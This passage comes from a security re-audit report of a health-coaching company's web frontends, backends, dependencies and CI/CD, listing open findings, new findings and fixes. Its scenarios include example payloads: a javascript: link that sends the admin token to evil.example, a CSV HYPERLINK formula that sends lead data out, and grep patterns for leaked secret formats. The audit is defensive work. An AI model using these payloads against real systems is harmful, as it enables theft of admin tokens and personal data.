- spl-webinar-frontend: `index.html`, `vite.config.js`, `src/main.jsx`, `src/lib/splApi.js` (new),
  `src/components/AdminPage.jsx` (new), plus the full diffs of `AppV1.jsx`, `AvailabilityBox.jsx`,
  `BookingModal.jsx`, `LeadDetails.jsx`; `App.jsx`, `content.js`, `index.html` diffs grepped for sinks.
- squeeze-pages: `mycare/index.html` script blocks (lines 20–36 and 549–935, i.e. all JS), `serve.js`,
  `build-watch.sh`; `myjourney/index.html` script blocks are byte-identical to mycare's (diffed).
- admin-frontend/public: `calendar-preview.html` (data lines), `admin-demo.html` config line,
  `templates/Leads_Upload_Template.xlsx` (unzipped: header row, comments, data-validation lists, core props).

Read in part (security-relevant code around every sink hit):
- `Admin.jsx` (23,330 lines): 140–160 (persistence/drafts), 1712–1770 (legacy CSV export), 1795–1850 (attribution cells / FE-1),
  5084–5120 (RecPlay), 5180–5195, 7510–7556 (Leads CSV export), 12600–12700 (coach form drafts),
  18370–18420 (Converted CSV export), 22484–22496 (act-as bridge), 22681 (signOut); full `git diff` of Admin.jsx grepped for sinks.
- `QueryChat.jsx` 95–135, `ChatMedia.jsx` 40–56, 325–345, 455–477 (FE-2), `organic/OrganicDashboard.jsx` 62/130,
  `organic/organic.html` 1139–1157 (FE-3), `adfarmer/views/AbTest.jsx` 755–785, `adfarmer/lib/splits.js` 555–575 + diff,
  `rbmodule/RbModule.jsx` + `rbData.js` diffs, `PaySupport.jsx` diff.
- New small admin components (`ConversionOnboardCard.jsx`, `LeadFormsPage.jsx`, `leadForms.jsx`, `ScriptsPage.jsx`,
  `SalesTodayCards.jsx`, `tmpages/OperationsPage.jsx`, `tmpages/AccountsPage.jsx`): grepped for href/src/window/document/RegExp/storage — no sinks.

Systematic grep over all six frontends (src + public + html): `dangerouslySetInnerHTML|innerHTML|outerHTML|insertAdjacentHTML|document.write|eval(|new Function|srcdoc`,
`href={ / src={ / window.open / location.* / .href =`, `postMessage / 'message' listeners`, `createElement('script')`,
`localStorage / sessionStorage`, secret patterns (`rzp_live_/rzp_test_`, `AKIA`, `AIza`, `sk-`, `-----BEGIN`, `postgres://`, `xox?-`, `ghp_`) and every `import.meta.env.*`.

Backend lines read only to confirm frontend exploitability: `199-funnel-backend/src/routes/leads.js` 40–84,
`payment.js` 510–560, `routes/splAdmin.js` 1–80; `admin-backend/src/routes/chat.js:29,43`, `queries.js:33,48`,
`lib/storage.js` diff + 112–177, `routes/meet.js` 140–157; grep for `nosniff|Content-Security-Policy|helmet|X-Frame` in admin-backend and deploy/.

---

### Prior findings re-check

| ID | Old severity | Status | Evidence |
|---|---|---|---|
| FE-1 (= V3 #2) | high → medium (V3) | **OPEN** | `admin-frontend/src/admin/Admin.jsx:1836-1840` unchanged in substance (moved from 1902): `<a href={r.landing_page_url} target="_blank" rel="noopener noreferrer">{r.landing_page_url}</a>`. Backend still only trims/cuts: `199-funnel-backend/src/routes/leads.js:75,83` `const s = (v, n = 200) => (v == null ? null : String(v).trim().slice(0, n) \|\| null)` … `const landingPage = s(req.body?.landing_page_url, 500)` (same in admin-backend 34, funnel-backend 46, funnel2-backend 34). React still 18.3.1 (`package-lock.json:3508-3509`). No `safeHref` helper exists anywhere. The real-browser test V3 asked for was not done (out of scope here — read-only). **The same sink was copied into new code — see G-N26-1.** |
| FE-2 (= V3 #1, H8) | high | **OPEN** | Frontend unchanged since 3e7a26d (QueryChat/ChatMedia/TeamChat not in the diff). `QueryChat.jsx:102-103` `const blob = b.type && b.type !== 'application/octet-stream' ? b : new Blob([b], { type: att.mime \|\| b.type \|\| '' })` / `const v = { url: URL.createObjectURL(blob), blob }`; `ChatMedia.jsx:44` `const isPdf = mime === 'application/pdf' \|\| ext === 'pdf'`; `ChatMedia.jsx:467` `{pdf && <a href={item.url} target="_blank" rel="noopener noreferrer" …>Open</a>}`. Backend side also unchanged: `chat.js:29` / `queries.js:33` `multer({ storage: multer.memoryStorage(), limits: {…} })` (no fileFilter), `chat.js:43` / `queries.js:48` `const mime = f.mimetype \|\| 'application/octet-stream'`, `storage.js:166,177` `'Content-Type': mimetype,`. Only `admin-backend/src/adfarmer/app.js:433-435` sets nosniff/X-Frame-Options, and only for Ad Farmer responses. |
| FE-3 | medium | **OPEN** | `organic/` not in the diff. `OrganicDashboard.jsx:62` `URL.createObjectURL(new Blob([html.replace('<!--ORGANIC:BOOT-->', () => boot)], { type: 'text/html' }))`; `:130` `<iframe ref={frameRef} src={url} title="Organic dashboard" className="org-frame" onLoad={onFrameLoad} />` (no `sandbox`); `organic.html:1141` `nm = s => NAMES[s] \|\| s;`, `:1156` `SRC.map(k=>'<option value="'+k+'">'+nm(k)+'</option>')`, `:1180` `$('bk').innerHTML=SRC.map(k=>'<div class="row"><span>'+nm(k)+'</span>…` |
| FE-4 | medium | **OPEN** | `admin-frontend/index.html:17-29` still loads `'https://connect.facebook.net/en_US/fbevents.js'` with `fbq('init', '989839327359533'); fbq('track', 'PageView');` and the `<noscript>` pixel at 35-37. |
| FE-5 | medium | **OPEN** (backend) | `199-funnel-backend/src/routes/payment.js:521-523` `SELECT paid, paid_at, slot_date, slot_time, slot_status, rzp_order_id, name, email, rzp_payment_id FROM leads WHERE phone = $1`; `:558` `name: lead.name, email: lead.email \|\| null, mobile: phone, paymentId: lead.rzp_payment_id \|\| null,` (also 601). PaymentSuccess.jsx in all funnel frontends unchanged. |
| FE-6 | low | **OPEN** | `adminApi.js:37-41` `export const getToken = () => localStorage.getItem(TOKEN_KEY) \|\| ''` … `export const clearToken = () => { if (ACT_AS) return; localStorage.removeItem(TOKEN_KEY); localStorage.removeItem(ROLE_KEY) }`; `Admin.jsx:22681` `const signOut = () => { if (actingAs()) return; adminApi.auditEvent('logout'); clearToken(); setAuthed(false); setRoleState(''); setOrgRole(''); setMeName('') }` — still no `disableNotifications()` and no clearing of `vslps:*`. Worse since 1861627: the coach 1:1 draft (`Admin.jsx:12602` `const hcmDraftKey = \`draft-hcm:${row.phone}\``, `:12664` `psWrite(hcmDraftKey, f)`) now includes the onboarding block (`:12636` `onboard: Object.fromEntries(ONBOARD_FIELDS…`) — address, medical history, alternate phone — kept up to 24 h in localStorage after sign-out. |
| FE-7 | low | **OPEN** | `adfarmer/views/Creative.jsx:1244-1245` `<a href={r.meta.creativeLink} target="_blank" rel="noreferrer noopener">`; `adfarmer/views/AbTest.jsx:775-776` (rewritten, moved from 1046) `{p.url ? ( <a href={p.url} target="_blank" rel="noreferrer" title={p.url}>`; `MarketingAnalytics.jsx:460` `<a key={j} href={s.url} …>`; `aibot/components/ChatBox.jsx:109` `href={source.url}`. Note: `Splits.jsx:849` `tryLink` is safe — built by `splits.js:563` `if (!/^https?:\/\//i.test(base)) base = "https://" + base;` + `new URL(base)`. |
| FE-8 | low | **OPEN** | `deploy/` has only `nginx/1to1consult.myhealthschool.in.conf` with `add_header Cache-Control …` (43, 49); no CSP / frame-ancestors / nosniff anywhere in the repo for any frontend host; no `<meta http-equiv="Content-Security-Policy">` in any index.html. (Live headers not re-checked — read-only, no network.) |
| FE-9 | low | **OPEN** | `admin-frontend/public/calendar-preview.html:104-107` `// real rows pulled from the DB for 2026-06-28` … `name: 'Venikala Dharani'`, `name: 'Thilagavathy Selvaraj'`; `admin-demo.html` still in `admin-frontend/public`, `funnel-frontend/public`, `funnel2-frontend/public`, `199-funnel-frontend/public` (line 228 `/* ===== CONFIG — leave token blank for sample data; paste ADMIN_TOKEN for LIVE ===== */`, token blank). |

Counts: **9 OPEN, 0 FIXED, 0 PARTIAL** (V3 #1 and #2 are FE-2 and FE-1 and share their status).

---

### New findings

#### G-N26-1 — New Marketing Board "Leads" view adds a second unvalidated `landing_page_url` link (same `javascript:` sink as FE-1)
**Severity: medium** (same rating as FE-1 after V3; becomes high if the real-browser test for FE-1 shows the script runs)

**What's wrong.** Ad Farmer → Marketing Board (new, 2026-11-23) has a "Leads" view that lists every 199 lead from `/leads` and renders the public, unvalidated `landing_page_url` as a clickable link, exactly like FE-1. So the fix for FE-1 now has to be made in two places; fixing only `Admin.jsx` leaves this one live.

`admin-frontend/src/admin/adfarmer/views/MarketingBoard.jsx:901-905`
```jsx
                  <td data-label="Landing page" className="mboard__trunc" title={r.landing_page_url || ""}>
                    {r.landing_page_url ? (
                      <a href={r.landing_page_url} target="_blank" rel="noopener noreferrer">
                        {r.landing_page_url}
                      </a>
```
Rows come from `MarketingBoard.jsx:360` `const d = await adminApi.leadsPage({ funnel: "199", limit: LEADS_PAGE, offset: state.rows.length, from, to, sort: "newest" });`. The value is stored from the public form with only `s()` (`199-funnel-backend/src/routes/leads.js:75,83`, quoted in the table above).

**Scenario.** Anyone posts `POST /api/leads` to the ₹199 backend with a fresh phone and `landing_page_url: "javascript://x/%0afetch('https://evil.example/?t='+localStorage.vsl_admin_token)"`. A marketing user or admin opens Ad Farmer → Marketing Board → Leads and clicks the URL-looking link. Whether the script runs depends on the same `target=_blank` + `noopener` browser behaviour V3 flagged for FE-1; any later removal of `target` makes it run in the admin origin and leak the admin token.

**Fix.** One shared helper, used by every data-driven `href` (FE-1, FE-7, this one):
```js
export const safeHref = (u) => { try { const x = new URL(String(u || '')); return /^https?:$/.test(x.protocol) ? x.href : null } catch { return null } }
```
Render `<a>` only when `safeHref(...)` returns a value, else plain text. Also reject non-http(s) `landing_page_url` in all four backend `leads.js` routes.

---

#### G-N26-2 — CSV exports of leads do not neutralise formulas (public-controlled name / UTM / landing fields)
**Severity: low**

**What's wrong.** The admin Leads export, the Converted-leads export (new since 3e7a26d, f139f620) and the legacy Leads export quote values but never neutralise a leading `= + - @`. The legacy one doesn't even double embedded quotes, so a `"` in a value breaks out of its cell. The public lead endpoint accepts any non-empty name (`199-funnel-backend/src/routes/leads.js:63` `const name = String(req.body?.name || '').trim()` … `if (!name || !phone) return res.status(400)…`), and UTM / landing fields only get `s()`. The new Marketing Board and RB Module exports already do it correctly (`MarketingBoard.jsx:147-152` `const safe = /^[=+\-@\t\r]/.test(t) ? \`'${t}\` : t;`; `RbModule.jsx:511`), so this is an inconsistency.

`admin-frontend/src/admin/Admin.jsx:7544-7546` (Leads export; cells include `name: r.name || ''` at 7521 and `landing: r.visit_landing_page || r.landing_page_url || ''` at 7540)
```js
    const esc = (v) => `"${String(v).replace(/"/g, '""')}"`
    const csv = [cols.map((k) => label[k] || k), ...all.map((r) => cols.map((k) => cell(r, k)))]
      .map((line) => line.map(esc).join(',')).join('\r\n')
```
`Admin.jsx:18414-18415` (Converted export, new)
```js
    const esc = (v) => `"${String(v ?? '').replace(/"/g, '""')}"`
    const csv = [EXPORT_COLS.map((c) => c[0]), ...shown.map((r) => EXPORT_COLS.map((c) => c[1](r)))].map((l) => l.map(esc).join(',')).join('\r\n')
```
`Admin.jsx:1751` (legacy Leads export; first column is `r.name`, line 1734)
```js
    const csv = [head, ...lines].map((row) => row.map((c) => `"${String(c ?? '')}"`).join(',')).join('\n')
```
(Same pattern, lower exposure, at 5189, 9207, 11528, 11796 and `adfarmer/lib/store.js:527`.)

**Scenario.** An outsider registers with name `=HYPERLINK("https://evil.example/?d="&B2&C2,"Open details")`. An admin exports leads and opens the CSV in Excel / Google Sheets; the cell shows a link that sends neighbouring cells (phone, etc.) to the attacker when clicked. Older Excel with DDE enabled could run commands. Needs the victim to click / accept a warning, hence low.

**Fix.** Move `csvCell` from MarketingBoard into a shared helper and use it in every export (it neutralises the formula prefix and doubles quotes). Optionally also strip a leading `= + - @` from `name` on the public lead routes.

---

#### G-N26-3 — Public lead-upload template lists staff coach names
**Severity: low (information only)**

`admin-frontend/public/templates/Leads_Upload_Template.xlsx` is served without login (`LeadUploadModal.jsx:20` `const TEMPLATE_URL = '/templates/Leads_Upload_Template.xlsx'`, Vite copies `public/` to the site root). Its data-validation list for "Assigned HC" holds 15 health-coach names (sheet1.xml `<formula1>"No coach,Aarifa Bathool,Afira Farheen,ARUN KUMAR,…"`). No lead or patient data in it (header row only, 1,001 empty validation rows; creator `openpyxl`). Not new code (commit 9600361 predates 3e7a26d) but the old review did not list it.

**Scenario.** Anyone fetching `https://<admin host>/templates/Leads_Upload_Template.xlsx` gets the coaching staff roster — useful for phishing / social engineering of staff ("this is Aarifa from the coaching team").

**Fix.** Serve the template from an authenticated admin endpoint (the upload modal already has the token), or build the dropdown list at download time from `/users`, and drop the static copy from `public/`. Do it together with the FE-9 clean-up.

---

### Areas checked with no issue

- **No `dangerouslySetInnerHTML`, `eval`, `new Function` or `srcdoc`** in any of the six frontends. `innerHTML` is only used in organic.html (FE-3), the static/demo HTML in `public/` (FE-9; admin-demo escapes data), `searchClear.js:62` (static SVG) and `VslVideo.jsx` (clearing to `''`).
- **New Google Meet UI (`MeetLink.jsx`)**: the only data-driven `href`s are `joinUrl` and a `wa.me` link. `joinUrl` is `d.link.meeting_uri` (+ `?authuser=` encoded). The coach-pasted "own link" is reduced server-side to a validated code (`routes/meet.js:146-147` `const code = meetingCodeOf(req.body?.url)` … 400 if none) and stored as `space.meetingUri || \`https://meet.google.com/${code}\`` (157), so a coach cannot plant a `javascript:` URL. Recordings play in `<video src>` only (no script execution). Message text goes through `encodeURIComponent`.
- **New Sales → Audit page (`audit/AuditPage.jsx`)**: transcripts, setter/coach form history and lead fields are rendered as React text; recordings go to `<audio>`/`<video src>` and `RecPlay` (`Audio().src`) — no link or HTML sink.
- **New Marketing Board CSV export** neutralises formulas correctly (`csvCell`, lines 147–152); column presets in localStorage are validated against the known column list on read (`readView`, 125–140).
- **New Settings → Forms / Script, Conversion onboarding card, Sales today cards, Operations / Accounts changes**: render admin- or coach-entered strings as React text; no href/src/HTML sinks.
- **SPL Webinar `/admin` (new)**: the login token lives in `sessionStorage` (`splApi.js:6-7`), is sent only as a Bearer header to the same-origin `/api/spl-admin/*`, is cleared on Log out and on any 401 (`AdminPage.jsx:137,158,180`), and the page adds `noindex,nofollow`. The password is checked server-side against a scrypt hash with an IP fail counter and a 12-hour HMAC token (`splAdmin.js:22-70`); no password or hash in the frontend. Public visitor id is random, no personal data.
- **SPL Webinar page changes** (v2 hero, AvailabilityBox, name rules accepting any script, `spl-details` event): no third-party scripts added (only Google Fonts; Razorpay checkout on demand), no sinks; the name regex `^\p{L}[\p{L}\p{M} .'-]*$` is client-side only.
- **Squeeze pages (unchanged)**: mycare and myjourney JS identical; errors written with `textContent`; redirect is the fixed same-origin `/watch` with copied query params (no open redirect); `serve.js` is a local preview with a path-traversal guard.
- **Act-as bridge** still checks origin both ways (`Admin.jsx:22489` posts to `window.location.origin`; `:22492` `if (e.origin === window.location.origin && e.data?.type === 'actas-go' …)`). Act-as reload URL carries only digit ids (`adminApi.js` `ACT_AS` regex `^\d+(,\d+)*$`).
- **Service worker** unchanged: focuses/opens only same-origin windows; `open` goes as message detail or an encoded `/?open=` query.
- **No secrets shipped**: only `VITE_API_URL`, `VITE_VSL_SRC`, `VITE_FREE_HOSTS` (and `DEV`) are read; no key/token/connection-string patterns in any frontend source, public file or HTML. Meta Pixel ids are public by design. The guide-demo fixture `meet.js` uses demo names/phones (`9000000xxx`) and `demo.coach@…` only.
- **No new third-party scripts in the admin** beyond the Meta Pixel (FE-4). `ProofVideos.jsx` (voomly), `VslVideo.jsx` (Vimeo) and `BookingModal.jsx` (Razorpay) under `admin-frontend/src/components` are funnel leftovers that `admin-frontend/src/main.jsx` never imports (it renders only `<Admin />`).
- **No frontend dependency changes** since 3e7a26d (no `package.json` / lock changes in any frontend).

### Not checked
- FE-1 / G-N26-1 in a real browser (does a `javascript:` href with `target=_blank rel=noopener` run?) — needs a browser test; rules here are read-only.
- Live response headers (CSP, nosniff, frame-ancestors) on the admin and funnel hosts — no network calls allowed.
- The remaining ~22,000 lines of `Admin.jsx` and the unchanged Ad Farmer / aibot views were covered by the sink grep only, as in the prior audit.

---

## B-H. H — Dependencies, git history, CI/CD, nginx

## H — Dependencies, secrets in git history, CI/CD, nginx/deploy (re-audit 26 Nov 2026)

Code: read-only clone of `main` @ 652b437 (`scratchpad/audit-main`). History: all 351 commits on all 9 refs
(`main`, `origin/main`, `origin/staging`, `origin/cognito`, `origin/feat/{appt-move-showup,hc-lead-agent,nadi-module}`,
`origin/mhs/amazing-dijkstra-qie7bk`, `origin/HEAD`). No tags, no stashes, no unreachable objects in the clone.

**Credentials met:** one committed default user password (see H-N26-2) — `NEW_USER_PASSWORD` in
`admin-backend/scripts/mhs-import2.mjs:33` and `admin-backend/scripts/mhs-merge.mjs:28`, length 6, digits only.
No other real credential anywhere in history. Values are not reproduced here.

### Files read

Completely:
- `.github/workflows/deploy.yml` (202 lines), `.github/workflows/deploy-staging.yml` (125), `.github/workflows/site-1to1consult.yml` (81); diff of all three vs 3e7a26d.
- `deploy/nginx/1to1consult.myhealthschool.in.conf` (51), `deploy/staging/level-up-2026-11-26.sql` (156, new).
- `admin-backend/scripts/migrate.mjs` (103, new — the step CI now runs), `admin-backend/package.json`.
- `199-funnel-backend/src/routes/splAdmin.js` (215, new; read because it is newly exposed through the 1to1consult nginx `/api/` location).
- `squeeze-pages/serve.js` (72), `squeeze-pages/build-watch.sh` (19), `squeeze-pages/.gitignore`.
- `aibot-backend/requirements.txt` (87), `aibot-backend/requirements-dev.txt` (4).
- `.gitignore` (secret section).
- npm audit JSON (prod-only and full) for all 9 lockfiles (saved in `scratchpad/audit-out/H-npm/`).

In part (to check one point): `admin-backend/scripts/schema-check.mjs`, `schema-baseline.mjs` (what they print); `admin-backend/migrations/*.sql` (grep for GRANT/ROLE/SECURITY DEFINER/COPY/passwords — none; content review belongs to the DB area);
`{funnel,funnel2,199-funnel}-backend/src/lib/storage.js` (serveMedia) + `src/index.js` (routes, listen, trust proxy); `admin-backend/src/lib/storage.js` (PRIVATE_KINDS);
`admin-backend/src/routes/{chat,queries,paysupport,checkins}.js` and `admin.js` 145, 225–248, 344–364, 10165–10175, 13640–13684 (multer use + auth order);
`admin-frontend/src/admin/ChatMedia.jsx` 60–75 (pdfjs); `admin-backend/scripts/mhs-import2.mjs` 1–40 and `mhs-merge.mjs` 280–296.

Tools: `npm audit` reached registry.npmjs.org for all 9 projects (real results, advisory ids returned). One extra direct query to the npm bulk-advisory endpoint for `multer` (see H-N26-1). `pip-audit` is not installed (nor importable) → Python deps NOT checked. `gh` CLI is not installed and the GitHub MCP connector failed to connect → **GitHub repo settings (visibility, branch protection, fork-PR policy, runner groups) NOT checked.** Nothing was installed.

---

### Prior findings re-check

Dependency lockfiles, nginx conf and the media/listen code are byte-identical to 3e7a26d (`git diff --stat 3e7a26d main -- '*/package-lock.json' deploy/nginx funnel*-backend/src/lib/storage.js` = no change).

| ID | Old sev | Status | Evidence (current code) |
|---|---|---|---|
| MEDIA-1 public funnel `/media/:id` serves private kinds | high | **OPEN** | `199-funnel-backend/src/lib/storage.js:128-131` (identical in funnel-backend, funnel2-backend — `diff` = same): `export async function serveMedia(req, res) {` / `const meta = await query(\`SELECT mimetype, s3_key, octet_length(data) AS size FROM media WHERE id = $1\`, [id])` — no `kind` filter. Route still public: `199-funnel-backend/src/index.js:37 app.get('/media/:id', ah(serveMedia))`; nginx still proxies it: `deploy/nginx/1to1consult.myhealthschool.in.conf:29 location ~ ^/(api|media|uploads)/ {`. admin-backend keeps its deny-list (`storage.js:135 const PRIVATE_KINDS = new Set(['query', 'checkin', 'chat'])`), funnel copies do not. |
| CI-1 any push can run code on prod self-hosted runner (passwordless sudo) | high | **OPEN** (code unchanged; GitHub-side mitigations unverifiable) | `deploy.yml:39 runs-on: self-hosted`; `site-1to1consult.yml:23 runs-on: self-hosted`, `:33 sudo -n true \|\| { echo "runner user has no passwordless sudo"; exit 1; }`. No CODEOWNERS / workflow restriction in repo. Runner group / "selected workflows" / branch rulesets live in GitHub settings — not checkable here. |
| CI-2 prod box runs full `npm ci` (dev deps + install scripts) | medium | **OPEN** | `deploy.yml:120 npm --prefix "$fe" ci` and `:122 (cd "$fe" && npx vite build --outDir dist.new --emptyOutDir)`; backends `:91-97 npm --prefix … ci --omit=dev` without `--ignore-scripts`. |
| CI-3 staging pipeline hardening | low | **OPEN** | `deploy-staging.yml:25 uses: appleboy/ssh-action@v1.2.0` (mutable tag, receives `STAGING_SSH_KEY`); `:55-58 npm --prefix funnel-backend ci` … (full install with scripts); comment `:8-10` still says staging SSH is not IP-restricted. |
| DEP-1 funnel backends express 4.22.2 / body-parser 1.20.5 / qs 6.15.2 / proxy-addr 2.0.7 | medium | **OPEN** | Same versions in all three lockfiles. `npm audit --omit=dev` = 2 critical (express, proxy-addr), 1 high (body-parser GHSA-v422-hmwv-36x6, GHSA-27r3-jxmh-p828), 1 moderate (qs GHSA-x5fp-wj9c-mxmx, GHSA-4mjr-xmp4-gh2g, GHSA-6pq8-jhm2-2vcw) per backend. Still no `trust proxy` in any funnel backend (only `admin-backend/src/index.js:73`, `adfarmer/app.js:428`) → proxy-addr advisory still unreachable; rating stays medium. `199-funnel-backend/src/index.js:27 app.use(express.json())`. |
| DEP-2 admin-backend body-parser 1.20.8, qs 6.16.0, uuid 8.3.2 | low | **OPEN** | Lockfile: express 4.22.3, body-parser 1.20.8, qs 6.16.0, uuid 8.3.2 (via exceljs 4.4.0). Prod audit: 3 high (body-parser GHSA-27r3-jxmh-p828 + express + express-rate-limit via express), 3 moderate (qs GHSA-6pq8-jhm2-2vcw, exceljs→uuid GHSA-w5hq-g745-h8pq). |
| DEP-3 admin-frontend pdfjs-dist 5.7.284 (GHSA-hq66-cqwq-w95j) | medium | **OPEN** | Lockfile `pdfjs-dist 5.7.284`; still used: `ChatMedia.jsx:64 import('pdfjs-dist/legacy/build/pdf.min.mjs'),` … `:73 return lib.getDocument({ data, worker, isEvalSupported: false }).promise`. |
| DEP-4 admin-frontend axios/follow-redirects, pptxgenjs/image-size | low | **OPEN** | axios 1.20.0 → follow-redirects 1.16.1 (GHSA-mrwp-f3q8-3g9p); pptxgenjs 3.12.0 → image-size 1.2.1 (GHSA-5p2g-fcmc-qvqq, GHSA-w3rx-r6r6-pgpr). Prod audit admin-frontend = 5 high (these 4 packages + pdfjs-dist). |
| DEP-5 dev-only toolchain (vite 6.4.3 etc.) | low | **OPEN** | Full audit: admin-frontend 17 (16 high, 1 mod); funnel/funnel2/199/spl-webinar frontends 13 each (12 high, 1 mod). vite 6.4.3 (GHSA-9jrq-w75r-8gcw, GHSA-rq7h-c2jc-7f22, launch-editor ×3), postcss, nanoid, browserslist, source-map-js, babel chain. Still built on the prod box (CI-2). |
| NGX-1 1to1consult: no HSTS / security headers | low | **OPEN** | conf unchanged; `:47-50 location / { try_files $uri $uri/ /index.html; add_header Cache-Control "no-cache"; }` — no `Strict-Transport-Security`, `X-Content-Type-Options`, `X-Frame-Options`/CSP, `Referrer-Policy`. No helmet/header middleware in 199-funnel-backend either. |
| NGX-2 Node backends bind 0.0.0.0 | low | **OPEN** | `199-funnel-backend/src/index.js:103 app.listen(config.port, () => {` (same in funnel/funnel2 :98); `admin-backend/src/index.js:228 const server = app.listen(config.port, () => {`. |
| Secrets in git history (prior: none) | — | **Still none of the credential types searched** — but a committed default *user password* was missed by the prior scan; see H-N26-2. | Method below. |

Counts: 11 OPEN, 0 FIXED, 0 PARTIAL (+ history: clean of keys/tokens, one new default-password finding).

---

### New findings

#### H-N26-1 — `multer 1.4.5-lts.1` has 11 published DoS advisories that `npm audit` does not report
**Severity: medium**

**What.** All four backends lock `multer 1.4.5-lts.1`. Because the version carries a prerelease tag (`-lts.1`), the npm advisory matcher does not match it, so `npm audit` (and the previous audit) showed nothing. Querying the same registry endpoint for `multer@1.4.5` returns 11 advisories, 10 rated high, all DoS, e.g. GHSA-4pg4-qvpc-4q3h (`>=1.4.4-lts.1 <2.0.0`, malformed request), GHSA-g5hg-p3ph-g8qg (`<2.0.1`, unhandled exception), GHSA-fjgf-rc76-4x9p (`<2.0.2`), GHSA-44fp-w29j-9vj5 (memory leak, `<2.0.0`), GHSA-xf7r-hgr6-v32p / GHSA-v52c-386h-88mc (`<2.1.0`), GHSA-5528-5vmv-3xc2 (`<2.1.1`), GHSA-72gw-mp4g-v24j (`<2.2.0`), GHSA-wc9g-mqfw-jrwm / GHSA-535w-7cp7-47q4 (`<2.3.0`), plus low GHSA-qvfw-j98x-7q72. Several explicitly list `>=1.4.4-lts.1`, i.e. this exact line.

**Where reachable.** Funnel backends: multer is only used in their `routes/admin.js`, which none of them mounts → not reachable. admin-backend: every multer route sits behind the staff-token middleware (`admin.js:227-245`), so any signed-in staff user (or anyone holding a C1-forged token, if C1 is still open) can send the crafted multipart body. admin-backend is one Node process that also serves webhooks, crons, `/api/v1`, MCP.

```js
// admin-backend/src/routes/chat.js:29-30
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: MAX_FILE_BYTES, files: MAX_FILES } })
const takeFiles = (req, res, next) => upload.array('files', MAX_FILES)(req, res, (err) => {
```
```js
// admin-backend/src/routes/checkins.js:26-27
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 3 * 1024 * 1024, files: 1 } })
const takePhoto = (req, res, next) => upload.single('photo')(req, res, (err) => {
```
(also `routes/queries.js:33-35`, `routes/paysupport.js:26-27`, `routes/admin.js:145`, `:10172`, `:13640`/`:13681`.)

**Scenario.** A setter (lowest-privilege staff) posts to `POST /api/admin/checkins/in` a multipart body with deeply nested / oversized-index field names (GHSA-72gw / GHSA-535w) or a malformed part (GHSA-4pg4). The parser recurses / leaks / throws; repeated requests exhaust memory or CPU of the single admin-api process (`uncaughtException` is caught at `index.js:217`, so the leak/CPU variants are the realistic outage path). Admin panel, payment webhooks to admin-backend and crons stall until pm2 restarts it.

**Fix.** Upgrade to `multer@^2.3.0` in admin-backend (memoryStorage / `.single` / `.array` / `.fields` and the `LIMIT_*` error codes are unchanged in 2.x) and in the three funnel backends (or delete their unused `routes/admin.js` and drop the dependency). Add a CI/ops note that `npm audit` cannot see `-lts`-tagged versions; check such packages by hand.

#### H-N26-2 — Default password for importer-created coach accounts is committed, trivially guessable, and printed to logs
**Severity: medium** (needs a live check: whether those accounts still exist with that password)

**What.** Two data-import scripts create missing health-coach users with a fixed 6-digit password (value not reproduced; it is also spelled out in the file's header comment) and predictable e-mails `<name>@mhs.local`, and echo the e-mail/password pair to stdout. The memory notes say the 2026-08-16 merge was reverted, but `mhs-import2.mjs` (2026-08-19 second pass) is a separate run; whether its coaches were created, still enabled, or ever changed their password is not knowable from the repo.

```js
// admin-backend/scripts/mhs-import2.mjs:14 and :33   (mhs-merge.mjs:28 identical value)
//   • Coaches: Kokila→Gokila #21; the 4 missing coaches are created (pw <6 digits>).
const NEW_USER_PASSWORD = '<6 digits — redacted>'
```
```js
// admin-backend/scripts/mhs-merge.mjs:284-295
      const email = name.toLowerCase().replace(/[^a-z]/g, '') + '@mhs.local'
      const { salt, hash } = hashPassword(NEW_USER_PASSWORD)
      ...
         VALUES ($1,NULL,$2,$3,'health_coach',$4,'Sales','pramoth') RETURNING id`,
      ...
      console.log(`[commit] created coach ${name} → #${ins.rows[0].id} (${email} / ${NEW_USER_PASSWORD})`)
```
Commits: introduced `9d490d0` (mhs-merge.mjs) and `fde10a4` (mhs-import2.mjs); still in `main` tree.

**Scenario.** Anyone with read access to the repo (or anyone guessing the most common 6-digit password against a guessable `firstname@mhs.local`) signs in at the staff login as such a coach and gets coach access to leads, consult forms and "converted" actions (see H6 in the old report). The e-mail login path is rate-limited, but the first guess is the right one.

**Fix.** Live: `SELECT id, name, email, enabled, is_active FROM users WHERE email ILIKE '%@mhs.local'` → for each, disable or force a password reset (and bump token version once AUTH-2 lands). Code: replace the constant with `crypto.randomBytes(12).toString('base64url')` per user, never log it, and require a change on first login.

#### H-N26-3 — New deploy-time migration step: no lock/statement timeout, no pre-migration backup, guard always bypassed
**Severity: low**

**What.** Since 7efea32 every push to `main` runs all pending SQL migrations against the production DB, with the app's own `DATABASE_URL` role, *while the old processes are still serving traffic* (restart comes later). `migrate.mjs` runs each file in one transaction with no `lock_timeout` / `statement_timeout`, takes no backup first, and the only "expand-only" protection is a comment. Both workflows hard-code `--production`, so the host/db-name guard never applies in CI (staging included — if the staging `.env` ever pointed at prod, the guard would not stop it).

```yaml
## .github/workflows/deploy.yml:103-104   (deploy-staging.yml:63-64 identical)
          STEP="migrate"
          (cd admin-backend && node scripts/migrate.mjs --deploy --production)
```
```js
// admin-backend/scripts/migrate.mjs:88-95
for (const f of pending) {
  const sql = fs.readFileSync(path.join(DIR, f), 'utf8')
  try {
    await c.query('BEGIN')
    await c.query(sql)
    await ensureLog()
    await c.query('INSERT INTO public.schema_migrations (name) VALUES ($1)', [f])
    await c.query('COMMIT')
```

**Scenario.** A future migration does `ALTER TABLE public.leads …` (needs ACCESS EXCLUSIVE). A long analytics query is running on `leads`; the ALTER waits for it, and every new read/write of `leads` (funnel sign-ups, Razorpay webhook confirms, setter screens) queues behind the waiting ALTER until the job's 30-minute timeout. Or: a destructive statement slips into a migration; it commits before health checks, and the automatic code rollback (`deploy.yml:60-80`) cannot undo it, with no backup taken. Migrations also print the DB host:port/name into Actions logs (`migrate.mjs:45`) — not a secret, just internal topology visible to anyone with repo read.

**Fix.** In `migrate.mjs`, run `SET lock_timeout = '5s'; SET statement_timeout = '5min'` inside each transaction (fail the deploy instead of stalling prod). Take a snapshot/`pg_dump` (or confirm an RDS/host snapshot) before applying. Add a CI check that rejects `DROP`/`RENAME`/`TRUNCATE`/`DELETE` in new migration files unless a reviewed marker is present. Keep `--production` out of the staging workflow (staging should never match the prod guard). Consider a separate migration role with DDL rights so the runtime `vsl_app` role can lose them later.

#### H-N26-4 — SPL admin login lockout is global because the consult backend sees every client as 127.0.0.1
**Severity: low** (cross-area: the funnels reviewer owns `splAdmin.js`; included here because the nginx proxy causes it)

